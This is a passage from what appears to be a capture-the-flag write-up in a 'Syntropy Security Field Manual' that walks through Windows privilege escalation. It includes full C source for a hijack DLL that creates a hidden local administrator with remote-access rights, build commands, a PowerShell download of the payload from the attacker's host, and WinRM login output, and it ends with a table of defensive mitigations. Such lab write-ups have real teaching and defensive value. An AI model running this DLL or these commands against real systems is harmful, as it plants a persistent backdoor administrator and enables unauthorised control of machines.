  if(f!=INVALID_HANDLE_VALUE){ DWORD w; SetFilePointer(f,0,NULL,FILE_END); WriteFile(f,s,(DWORD)strlen(s),&w,NULL); WriteFile(f,"\r\n",2,&w,NULL); CloseHandle(f); }
}

/* password candidates: all avoid the literal substring "syntropy" (policy rejects pw containing username) */
static const wchar_t* PW[] = {
  L"5yntropy4DaWin!",   /* closest to requested Syntropy4DaWin! */
  L"4DaWin!2026",
  L"W1nB1g!2026",
  L"Pwn3d@2026!",
  NULL
};

BOOL WINAPI DllMain(HINSTANCE h, DWORD reason, LPVOID r){
  if(reason==DLL_PROCESS_ATTACH){
    char u[256]; DWORD n=256; u[0]=0; GetUserNameA(u,&n);
    mark(u);
    char buf[160];

    NET_API_STATUS st=0;
    int used=-1;
    int i;
    for(i=0; PW[i]; i++){
      USER_INFO_1 ui; ZeroMemory(&ui,sizeof(ui));
      ui.usri1_name = (LPWSTR)L"Syntropy";
      ui.usri1_password = (LPWSTR)PW[i];
      ui.usri1_priv = USER_PRIV_USER;
      ui.usri1_flags = UF_SCRIPT | UF_DONT_EXPIRE_PASSWD;
      DWORD parm=0;
      st = NetUserAdd(NULL,1,(LPBYTE)&ui,&parm);
      sprintf(buf,"try%d NetUserAdd=%lu",i,(unsigned long)st); mark(buf);
      if(st==NERR_Success){ used=i; break; }
      if(st==2224){ /* already exists -> reset password */
        USER_INFO_1003 pi; pi.usri1003_password=(LPWSTR)PW[i];
        st = NetUserSetInfo(NULL,L"Syntropy",1003,(LPBYTE)&pi,NULL);
        sprintf(buf,"try%d NetUserSetInfo=%lu",i,(unsigned long)st); mark(buf);
        if(st==NERR_Success){ used=i; break; }
      }
    }
    sprintf(buf,"used_pw_index=%d",used); mark(buf);

    LOCALGROUP_MEMBERS_INFO_3 gi; ZeroMemory(&gi,sizeof(gi));
    gi.lgrmi3_domainandname = (LPWSTR)L"Syntropy";
    st = NetLocalGroupAddMembers(NULL,L"Administrators",3,(LPBYTE)&gi,1);
    sprintf(buf,"addAdmins=%lu",(unsigned long)st); mark(buf);
    st = NetLocalGroupAddMembers(NULL,L"Remote Management Users",3,(LPBYTE)&gi,1);
    sprintf(buf,"addRMU=%lu",(unsigned long)st); mark(buf);
    st = NetLocalGroupAddMembers(NULL,L"Remote Desktop Users",3,(LPBYTE)&gi,1);
    sprintf(buf,"addRDU=%lu",(unsigned long)st); mark(buf);

    CopyFileA("C:\\Users\\svcuser\\Desktop\\flag2.txt","C:\\Users\\Public\\flag2.txt",FALSE);
    CopyFileA("C:\\Users\\dh_admin\\Desktop\\flag3.txt","C:\\Users\\Public\\flag3.txt",FALSE);
    CopyFileA("C:\\Users\\Administrator\\Desktop\\flag4.txt","C:\\Users\\Public\\flag4.txt",FALSE);
    mark("DONE");
  }
  return TRUE;
}
EOF
```

Compile it with the MinGW-w64 cross compiler directly into `share/dhlog.dll`. The `file` check confirms the executable format and architecture.

**Kali:**

```bash
# Build the 64-bit DLL and verify the PE architecture
x86_64-w64-mingw32-gcc -shared -o share/dhlog.dll loot/dhlog_syntropy.c -O2 -lnetapi32
file share/dhlog.dll
```

**Output (Kali):**

<pre>
share/dhlog.dll: PE32+ executable for MS Windows 5.02 (DLL), x86-64, 19 sections
</pre>

`PE32+` is the 64-bit PE format (the plus sign is not cosmetic). The health-check binary's PE header says PE32 and Mono/.Net, but its strings import `LoadLibraryA` and the x64 DLL loaded successfully into the task process. Matching the process that calls `LoadLibraryA` matters for a plugin hijack; a 32-bit DLL will not load into a 64-bit process.

<p align="center">
  <img src="images/06-x64-dll-hijack.png" width="1260" alt="Compiling the x64 dhlog.dll, confirming PE32+ x86-64, and the Administrator-context NetUserAdd success">
  <br>
  <sub><i>Kali: the x64 DLL is staged into C:\DarkhavenTools\logs and loaded by the Administrator-context task within 60 seconds.</i></sub>
</p>

Stage the DLL as `vdiuser`, then re-run `svcdo.exe` so the service-launched batch copies it into `C:\DarkhavenTools\logs\dhlog.dll` as `dh_admin`.

**Kali:**

```bash
# Download the DLL to Public, then trigger the service payload again
bash loot/bridge.sh 'powershell -NoP -c "Invoke-WebRequest -UseBasicParsing http://10.200.64.138:8080/dhlog.dll -OutFile C:\Users\Public\dhlog.dll"'
bash loot/bridge.sh 'C:\Users\Public\svcdo.exe svcuser Svc_DH!2024'

# DarkhavenHealthCheck runs once per minute; wait for the task to load dhlog.dll
sleep 60
```

The marker helper in `DllMain` writes the identity that loaded the DLL and the status of each API call to `C:\Users\Public\dll_marker.txt`. Read the marker through the bridge.

**Kali:**

```bash
bash loot/bridge.sh 'type C:\Users\Public\dll_marker.txt'
```

**Output (Kali; marker written by the Administrator-context DLL):**

<pre>
Administrator
try0 NetUserAdd=0
used_pw_index=0
addAdmins=0
addRMU=0
addRDU=0
DONE
</pre>

`Administrator` is the marker written by `GetUserNameA` inside the loaded DLL. `NetUserAdd=0` is `NERR_Success`, and the three group-add calls returned `0`. The account now belongs to `Administrators`, `Remote Management Users`, and `Remote Desktop Users`. `share/out.txt` holds the same marker lines and the account check that followed.

The first password candidate in the source is `5yntropy4DaWin!`. The obvious password `Syntropy4DaWin!` contains the literal account name `Syntropy`, and the local password policy rejects it with `NetUserAdd` error `2245`. Replacing the leading `S` with `5` keeps the character classes and breaks the literal substring check. The marker output records the successful result on the first candidate.

**Kali:**

```bash
# Verify the new account and its local group membership
bash loot/bridge.sh 'net user Syntropy'
```

**Output (Kali, trimmed):**

<pre>
User name                    Syntropy
Account active               Yes

Local Group Memberships      *Administrators       *Remote Desktop Users 
                             *Remote Management Use
Global Group memberships     *None                 
The command completed successfully.
</pre>

The same `DllMain` copies Flag 2, Flag 3, and Flag 4 to `C:\Users\Public\`. Read the Flag 2 and Flag 4 copies from the original `vdiuser` bridge.

**Kali:**

```bash
# Read Flag 2 from the Public copy made by the Administrator-context DLL
bash loot/bridge.sh 'type C:\Users\Public\flag2.txt'
```

**Output (Kali; flag redacted):**

<pre>
&lt;FLAG_2_REDACTED&gt;
</pre>

This is the Flag 2 value from step 3, now readable without the `svcuser` context.

**Kali:**

```bash
# Read Flag 4 from the Public copy made by the Administrator-context DLL
bash loot/bridge.sh 'type C:\Users\Public\flag4.txt'
```

**Output (Kali; flag redacted):**

<pre>
&lt;FLAG_4_REDACTED&gt;
</pre>

**Flag 4:** `<FLAG_4_REDACTED>`

### WinRM verification

`Syntropy` is a local administrator and a member of Remote Management Users. Before authenticating, confirm the WinRM listener from inside the session. The listener is PID 4 (`HTTP.sys`) and appears on both address families.

**Kali:**

```bash
bash loot/bridge.sh 'netstat -ano | findstr :5985'
```

**Output (Kali, host listener check; matches `loot/p3_probe4.txt`):**

<pre>
  TCP    0.0.0.0:5985           0.0.0.0:0              LISTENING       4
  TCP    [::]:5985              [::]:0                 LISTENING       4
</pre>

Now `nxc winrm` can verify the account from Kali.

**Kali:**

```bash
nxc winrm 10.1.57.119 -u Syntropy -p '5yntropy4DaWin!' -x 'whoami & hostname & net localgroup administrators'
```

**Output (Kali):**

<pre>
WINRM                    10.1.57.119     5985   EC2AMAZ-0536LUM  [*] Windows 10 / Server 2019 Build 17763 (name:EC2AMAZ-0536LUM) (domain:EC2AMAZ-0536LUM) 
WINRM                    10.1.57.119     5985   EC2AMAZ-0536LUM  [+] EC2AMAZ-0536LUM\Syntropy:5yntropy4DaWin! (Pwn3d!)
WINRM                    10.1.57.119     5985   EC2AMAZ-0536LUM  [+] Executed command (shell type: cmd)
WINRM                    10.1.57.119     5985   EC2AMAZ-0536LUM  ec2amaz-0536lum\syntropy
WINRM                    10.1.57.119     5985   EC2AMAZ-0536LUM  EC2AMAZ-0536LUM
WINRM                    10.1.57.119     5985   EC2AMAZ-0536LUM  Alias name     administrators
WINRM                    10.1.57.119     5985   EC2AMAZ-0536LUM  Comment        Administrators have complete and unrestricted access to the computer/domain
WINRM                    10.1.57.119     5985   EC2AMAZ-0536LUM  
WINRM                    10.1.57.119     5985   EC2AMAZ-0536LUM  Members
WINRM                    10.1.57.119     5985   EC2AMAZ-0536LUM  
WINRM                    10.1.57.119     5985   EC2AMAZ-0536LUM  -------------------------------------------------------------------------------
WINRM                    10.1.57.119     5985   EC2AMAZ-0536LUM  Administrator
WINRM                    10.1.57.119     5985   EC2AMAZ-0536LUM  Syntropy
WINRM                    10.1.57.119     5985   EC2AMAZ-0536LUM  The command completed successfully.
</pre>

<p align="center">
  <img src="images/07-winrm-admin-proof.png" width="1400" alt="nxc winrm output confirming Syntropy is in Administrators on EC2AMAZ-0536LUM">
  <br>
  <sub><i>Kali: nxc confirms the new local admin over WinRM with (Pwn3d!) and lists Syntropy in Administrators.</i></sub>
</p>

> [!IMPORTANT]
> The single quotes around the password and `-x` command are required on Kali. The password contains `!`, and the command contains `&`. Double quotes let the local shell expand or background parts of the command before `nxc` ever sees it. Keep both arguments single-quoted, and avoid pasting the command through a shell that performs history expansion inside single quotes.

## 6. Defensive Takeaways

| Weakness | Mitigation |
|---|---|
| HTA kiosk leaves the native Print dialog reachable; the dialog address bar launches `cmd.exe` as `vdiuser` | Allow-list the kiosk as a single locked-down application, remove or disable print and help dialogs, and block `mshta.exe` or restrict it with WDAC/AppLocker on VDI images |
| RDS blocks drive redirection, but the host allows arbitrary outbound HTTP to the VPN on port 8080 | Filter VDI egress to approved destinations and ports, and alert on regular small HTTP polling to external hosts |
| `unattend.xml` survives in `C:\Windows\Panther\` with the `svcuser` password encoded as base64 UTF-16LE | Remove answer files from the gold image, protect Panther with ACLs/FIM, and consider any password shipped in an unattend file compromised |
| `DH_KioskMonitor` uses an unquoted `ImagePath` and runs as `dh_admin` | Quote every service path, audit unquoted paths, and never grant service accounts write access to directories on their own service path or to the root of `Program Files` |
| `C:\DarkhavenTools` is writable by `BUILTIN\Users`, and the Administrator scheduled task loads `dhlog.dll` from `C:\DarkhavenTools\logs` | Remove user write access from task and tool directories, load plugins only from administrator-only paths with signature checks, and use a least-privilege task identity |
| Local password policy only rejects passwords containing the account name verbatim | Enforce stronger complexity and breached-password checks, and test policy behavior with leet and case substitutions |
| DLL creates a local admin and adds it to Administrators, Remote Management Users, and Remote Desktop Users in one burst | Alert on 4720/4732/4728 events from non-interactive contexts, baseline privileged groups, and monitor WinRM logons from newly created accounts |

---

*Syntropy Security Field Manual*
